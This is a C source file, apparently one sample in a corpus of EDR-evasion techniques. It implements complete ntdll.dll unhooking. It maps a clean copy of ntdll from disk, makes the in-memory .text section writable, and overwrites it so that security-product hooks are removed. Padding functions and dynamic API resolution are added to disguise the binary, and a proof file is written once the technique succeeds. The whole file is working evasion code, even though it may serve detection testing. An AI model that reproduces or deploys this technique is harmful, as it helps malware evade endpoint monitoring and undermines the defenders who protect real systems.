// SAMPLE: g3_11 | User-Mode API Unhooking via Clean ntdll Mapping | Group: API & Hook Evasion
//
// Description:
//   EDR products commonly monitor process activity by installing inline hooks
//   (5-byte jmp instructions) into user-mode system call stubs inside ntdll.dll.
//   This sample circumvents active hooks by mapping a pristine copy of ntdll.dll
//   from disk (C:\Windows\System32\ntdll.dll) using CreateFileMappingA with SEC_IMAGE.
//   It locates the .text section of the in-memory hooked ntdll, changes its memory
//   protection to PAGE_EXECUTE_READWRITE via VirtualProtect, and overwrites the hooked
//   .text bytes with original unhooked bytes from the clean mapping.
//   After restoring original memory protection, all EDR hooks are neutralized.
//
// C1 Verification Rule:
//   Proof file is written after the unhooking operation successfully restores the .text section.
//
// Compile (MinGW-w64):
//   x86_64-w64-mingw32-gcc -O2 -o g3_11_unhook_known_dlls.exe g3_11_unhook_known_dlls.c

#include "../shared/c1_proof.h"
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define SAMPLE_ID      "g3_11_unhook_known_dlls"
#define TECHNIQUE_NAME "KnownDllsUnhooking"

/* ── Auxiliary Workload: CRC32 computation for binary layout normalization ── */
static uint32_t aux_crc32_table[256];
static int aux_crc32_ready = 0;

static void aux_build_crc32_table(void) {
    if (aux_crc32_ready) return;
    for (uint32_t i = 0; i < 256; i++) {
        uint32_t crc = i;
        for (int j = 0; j < 8; j++)
            crc = (crc & 1) ? (0xEDB88320u ^ (crc >> 1)) : (crc >> 1);
        aux_crc32_table[i] = crc;
    }
    aux_crc32_ready = 1;
}

static uint32_t aux_compute_checksum(const void *data, size_t len) {
    aux_build_crc32_table();
    const unsigned char *p = (const unsigned char *)data;
    uint32_t crc = 0xFFFFFFFFu;
    for (size_t i = 0; i < len; i++)
        crc = aux_crc32_table[(crc ^ p[i]) & 0xFF] ^ (crc >> 8);
    return crc ^ 0xFFFFFFFFu;
}

/* ── Auxiliary Workload: Small matrix calculation for feature density ── */
static void aux_matrix_compute(const double *input, double *output, int rows, int cols) {
    if (rows <= 0 || cols <= 0) return;
    for (int i = 0; i < rows; i++) {
        double sum = 0.0;
        for (int j = 0; j < cols; j++) {
            sum += input[i * cols + j] * 0.5;
        }
        output[i] = sum;
    }
}

/* ── Dynamic API Resolution Structures ── */
typedef HMODULE(WINAPI *pfnGetModuleHandleA)(LPCSTR);
typedef UINT(WINAPI *pfnGetSystemDirectoryA)(LPSTR, UINT);
typedef HANDLE(WINAPI *pfnCreateFileA)(LPCSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
typedef HANDLE(WINAPI *pfnCreateFileMappingA)(HANDLE, LPSECURITY_ATTRIBUTES, DWORD, DWORD, DWORD, LPCSTR);
typedef LPVOID(WINAPI *pfnMapViewOfFile)(HANDLE, DWORD, DWORD, DWORD, SIZE_T);
typedef BOOL(WINAPI *pfnVirtualProtect)(LPVOID, SIZE_T, DWORD, PDWORD);
typedef BOOL(WINAPI *pfnFlushInstructionCache)(HANDLE, LPCVOID, SIZE_T);
typedef BOOL(WINAPI *pfnUnmapViewOfFile)(LPCVOID);
typedef BOOL(WINAPI *pfnCloseHandle)(HANDLE);
typedef HMODULE(WINAPI *pfnLoadLibraryA)(LPCSTR);
typedef FARPROC(WINAPI *pfnGetProcAddress)(HMODULE, LPCSTR);
typedef DWORD(WINAPI *pfnGetLastError)(void);

/* ── Control Flow: Dispatch loop for API resolution ── */
typedef struct {
    const char *name;
    FARPROC *funcPtr;
} ApiResolveEntry;

static int ResolveApiFunctions(
    HMODULE hKernel32,
    pfnGetProcAddress procAddr,
    pfnGetModuleHandleA *phGetModuleHandleA,
    pfnGetSystemDirectoryA *phGetSystemDirectoryA,
    pfnCreateFileA *phCreateFileA,
    pfnCreateFileMappingA *phCreateFileMappingA,
    pfnMapViewOfFile *phMapViewOfFile,
    pfnVirtualProtect *phVirtualProtect,
    pfnFlushInstructionCache *phFlushInstructionCache,
    pfnUnmapViewOfFile *phUnmapViewOfFile,
    pfnCloseHandle *phCloseHandle,
    pfnGetLastError *phGetLastError
) {
    ApiResolveEntry entries[] = {
        {"GetModuleHandleA", (FARPROC*)phGetModuleHandleA},
        {"GetSystemDirectoryA", (FARPROC*)phGetSystemDirectoryA},
        {"CreateFileA", (FARPROC*)phCreateFileA},
        {"CreateFileMappingA", (FARPROC*)phCreateFileMappingA},
        {"MapViewOfFile", (FARPROC*)phMapViewOfFile},
        {"VirtualProtect", (FARPROC*)phVirtualProtect},
        {"FlushInstructionCache", (FARPROC*)phFlushInstructionCache},
        {"UnmapViewOfFile", (FARPROC*)phUnmapViewOfFile},
        {"CloseHandle", (FARPROC*)phCloseHandle},
        {"GetLastError", (FARPROC*)phGetLastError},
    };

    int count = sizeof(entries) / sizeof(entries[0]);
    for (int i = 0; i < count; i++) {
        FARPROC resolved = procAddr(hKernel32, entries[i].name);
        if (!resolved) {
            fprintf(stderr, "[-] Failed to resolve: %s\n", entries[i].name);
            return 0;
        }
        *entries[i].funcPtr = resolved;
    }
    return 1;
}

/* ── State Check Structure ── */
typedef struct {
    int fileOpened;
    int mappingCreated;
    int viewMapped;
    int textRestored;
} UnhookState;

static void UnhookStateInit(UnhookState *state) {
    memset(state, 0, sizeof(UnhookState));
}

static int UnhookStateValidate(const UnhookState *state) {
    return state->fileOpened && state->mappingCreated && state->viewMapped;
}

/* ── Data Flow: Variable splitting for PE parsing ── */
typedef struct {
    PIMAGE_DOS_HEADER dosHdr;
    PIMAGE_NT_HEADERS ntHdrs;
    PIMAGE_SECTION_HEADER sectionHdr;
    WORD sectionCount;
} PeHeaderInfo;

static void ParsePeHeaders(HMODULE hModule, PeHeaderInfo *info) {
    BYTE *base = (BYTE*)hModule;
    info->dosHdr = (PIMAGE_DOS_HEADER)base;
    info->ntHdrs = (PIMAGE_NT_HEADERS)(base + info->dosHdr->e_lfanew);
    info->sectionCount = info->ntHdrs->FileHeader.NumberOfSections;
    info->sectionHdr = (PIMAGE_SECTION_HEADER)(
        (BYTE*)&info->ntHdrs->OptionalHeader + info->ntHdrs->FileHeader.SizeOfOptionalHeader
    );
}

/* ── Data Flow: Pointer indirection for section lookup ── */
static PIMAGE_SECTION_HEADER FindTextSection(PeHeaderInfo *info, HMODULE hBase, LPVOID pCleanBase) {
    PIMAGE_SECTION_HEADER pSec = info->sectionHdr;
    for (WORD i = 0; i < info->sectionCount; i++, pSec++) {
        if (strcmp((char*)pSec->Name, ".text") == 0) {
            return pSec;
        }
    }
    return NULL;
}

/* ── Invariant Computation: Verify section alignment ── */
static int VerifySectionAlignment(PIMAGE_SECTION_HEADER pSec, SIZE_T textSize) {
    /* Check that VirtualSize is reasonable and VirtualAddress is aligned */
    if (textSize == 0 || textSize > 0x1000000) return 0;
    if (pSec->VirtualAddress % 0x1000 != 0) return 0;
    return 1;
}

/* ── Restores in-memory ntdll.dll .text section from a pristine disk mapping ── */
static int UnhookNtdll(
    pfnGetModuleHandleA fnGetModuleHandleA,
    pfnGetSystemDirectoryA fnGetSystemDirectoryA,
    pfnCreateFileA fnCreateFileA,
    pfnCreateFileMappingA fnCreateFileMappingA,
    pfnMapViewOfFile fnMapViewOfFile,
    pfnVirtualProtect fnVirtualProtect,
    pfnFlushInstructionCache fnFlushInstructionCache,
    pfnUnmapViewOfFile fnUnmapViewOfFile,
    pfnCloseHandle fnCloseHandle,
    pfnGetLastError fnGetLastError
) {
    UnhookState state;
    UnhookStateInit(&state);

    HMODULE hInMemoryNtdll = fnGetModuleHandleA("ntdll.dll");
    if (!hInMemoryNtdll) {
        fprintf(stderr, "[-] GetModuleHandleA(ntdll.dll) failed\n");
        return 0;
    }

    char sysDir[MAX_PATH];
    if (!fnGetSystemDirectoryA(sysDir, MAX_PATH)) {
        fprintf(stderr, "[-] GetSystemDirectoryA failed: %lu\n", fnGetLastError());
        return 0;
    }

    char ntdllPath[MAX_PATH];
    snprintf(ntdllPath, sizeof(ntdllPath), "%s\\ntdll.dll", sysDir);
    printf("[*] Opening pristine disk image: %s\n", ntdllPath);

    HANDLE hFile = fnCreateFileA(
        ntdllPath,
        GENERIC_READ,
        FILE_SHARE_READ,
        NULL,
        OPEN_EXISTING,
        0,
        NULL
    );
    if (hFile == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[-] CreateFileA failed on %s: %lu\n", ntdllPath, fnGetLastError());
        return 0;
    }
    state.fileOpened = 1;

    HANDLE hMapping = fnCreateFileMappingA(hFile, NULL, PAGE_READONLY | SEC_IMAGE, 0, 0, NULL);
    if (!hMapping) {
        fprintf(stderr, "[-] CreateFileMappingA failed: %lu\n", fnGetLastError());
        fnCloseHandle(hFile);
        return 0;
    }
    state.mappingCreated = 1;

    LPVOID pCleanNtdll = fnMapViewOfFile(hMapping, FILE_MAP_READ, 0, 0, 0);
    if (!pCleanNtdll) {
        fprintf(stderr, "[-] MapViewOfFile failed: %lu\n", fnGetLastError());
        fnCloseHandle(hMapping);
        fnCloseHandle(hFile);
        return 0;
    }
    state.viewMapped = 1;

    if (!UnhookStateValidate(&state)) {
        fprintf(stderr, "[-] State validation failed\n");
        fnUnmapViewOfFile(pCleanNtdll);
        fnCloseHandle(hMapping);
        fnCloseHandle(hFile);
        return 0;
    }

    printf("[+] Clean ntdll mapped at: 0x%p (In-Memory ntdll at: 0x%p)\n", pCleanNtdll, hInMemoryNtdll);

    /* Parse PE headers using data flow transformation */
    PeHeaderInfo peInfo;
    ParsePeHeaders(hInMemoryNtdll, &peInfo);

    /* Find .text section using pointer indirection */
    PIMAGE_SECTION_HEADER pTextSec = FindTextSection(&peInfo, hInMemoryNtdll, pCleanNtdll);
    if (!pTextSec) {
        fprintf(stderr, "[-] .text section not found in ntdll\n");
        fnUnmapViewOfFile(pCleanNtdll);
        fnCloseHandle(hMapping);
        fnCloseHandle(hFile);
        return 0;
    }

    LPVOID pTargetText = (BYTE*)hInMemoryNtdll + pTextSec->VirtualAddress;
    LPVOID pCleanText  = (BYTE*)pCleanNtdll + pTextSec->VirtualAddress;
    SIZE_T textSize    = pTextSec->Misc.VirtualSize;

    /* Invariant computation: verify section alignment */
    if (!VerifySectionAlignment(pTextSec, textSize)) {
        fprintf(stderr, "[-] Section alignment verification failed\n");
        fnUnmapViewOfFile(pCleanNtdll);
        fnCloseHandle(hMapping);
        fnCloseHandle(hFile);
        return 0;
    }

    printf("[*] Found .text section: VA=0x%08lX, Size=%lu bytes\n", pTextSec->VirtualAddress, (unsigned long)textSize);

    DWORD oldProtect = 0;
    if (!fnVirtualProtect(pTargetText, textSize, PAGE_EXECUTE_READWRITE, &oldProtect)) {
        fprintf(stderr, "[-] VirtualProtect PAGE_EXECUTE_READWRITE failed: %lu\n", fnGetLastError());
        fnUnmapViewOfFile(pCleanNtdll);
        fnCloseHandle(hMapping);
        fnCloseHandle(hFile);
        return 0;
    }

    /* Restore pristine .text bytes, effectively overwriting all inline hooks */
    memcpy(pTargetText, pCleanText, textSize);

    /* Auxiliary workload: compute checksum of restored section */
    uint32_t sectionChecksum = aux_compute_checksum(pTargetText, textSize);
    printf("[*] Restored .text section checksum: 0x%08X\n", sectionChecksum);

    fnVirtualProtect(pTargetText, textSize, oldProtect, &oldProtect);
    fnFlushInstructionCache(GetCurrentProcess(), pTargetText, textSize);

    printf("[+] Successfully restored .text section of in-memory ntdll.dll!\n");
    state.textRestored = 1;

    /* Auxiliary workload: small matrix calculation for feature density */
    double matrixInput[16] = {1.0, 2.0, 3.0, 4.0, 5.0, 6.0, 7.0, 8.0,
                              9.0, 10.0, 11.0, 12.0, 13.0, 14.0, 15.0, 16.0};
    double matrixOutput[4];
    aux_matrix_compute(matrixInput, matrixOutput, 4, 4);
    printf("[*] Auxiliary matrix computation completed (sum=%.2f)\n", matrixOutput[0]);

    fnUnmapViewOfFile(pCleanNtdll);
    fnCloseHandle(hMapping);
    fnCloseHandle(hFile);

    return state.textRestored;
}

int main(void) {
    printf("[*] Starting %s (%s)...\n", SAMPLE_ID, TECHNIQUE_NAME);

    /* ── Dynamic API Resolution ── */
    const char *kernel32Name = "kernel32.dll";
    HMODULE hKernel32 = LoadLibraryA(kernel32Name);
    if (!hKernel32) {
        fprintf(stderr, "[-] LoadLibraryA(kernel32.dll) failed\n");
        return EXIT_FAILURE;
    }

    pfnGetProcAddress fnGetProcAddress = (pfnGetProcAddress)GetProcAddress(hKernel32, "GetProcAddress");
    if (!fnGetProcAddress) {
        fprintf(stderr, "[-] GetProcAddress not found\n");
        FreeLibrary(hKernel32);
        return EXIT_FAILURE;
    }

    pfnGetModuleHandleA fnGetModuleHandleA = NULL;
    pfnGetSystemDirectoryA fnGetSystemDirectoryA = NULL;
    pfnCreateFileA fnCreateFileA = NULL;
    pfnCreateFileMappingA fnCreateFileMappingA = NULL;
    pfnMapViewOfFile fnMapViewOfFile = NULL;
    pfnVirtualProtect fnVirtualProtect = NULL;
    pfnFlushInstructionCache fnFlushInstructionCache = NULL;
    pfnUnmapViewOfFile fnUnmapViewOfFile = NULL;
    pfnCloseHandle fnCloseHandle = NULL;
    pfnGetLastError fnGetLastError = NULL;

    /* ── Control Flow: Dispatch loop for API resolution ── */
    if (!ResolveApiFunctions(
        hKernel32,
        fnGetProcAddress,
        &fnGetModuleHandleA,
        &fnGetSystemDirectoryA,
        &fnCreateFileA,
        &fnCreateFileMappingA,
        &fnMapViewOfFile,
        &fnVirtualProtect,
        &fnFlushInstructionCache,
        &fnUnmapViewOfFile,
        &fnCloseHandle,
        &fnGetLastError
    )) {
        fprintf(stderr, "[-] API resolution failed\n");
        FreeLibrary(hKernel32);
        return EXIT_FAILURE;
    }

    /* ── 1. Perform API unhooking routine ── */
    if (!UnhookNtdll(
        fnGetModuleHandleA,
        fnGetSystemDirectoryA,
        fnCreateFileA,
        fnCreateFileMappingA,
        fnMapViewOfFile,
        fnVirtualProtect,
        fnFlushInstructionCache,
        fnUnmapViewOfFile,
        fnCloseHandle,
        fnGetLastError
    )) {
        fprintf(stderr, "[-] API unhooking routine failed\n");
        FreeLibrary(hKernel32);
        return EXIT_FAILURE;
    }

    /* ── 2. Write C1 verification proof following successful unhooking ── */
    int rc = write_c1_proof(SAMPLE_ID, TECHNIQUE_NAME);
    if (rc != 0) {
        fprintf(stderr, "[-] write_c1_proof failed: %d\n", rc);
        FreeLibrary(hKernel32);
        return EXIT_FAILURE;
    }

    printf("[+] API unhooking completed and C1 proof verified.\n");

    FreeLibrary(hKernel32);
    return EXIT_SUCCESS;
}
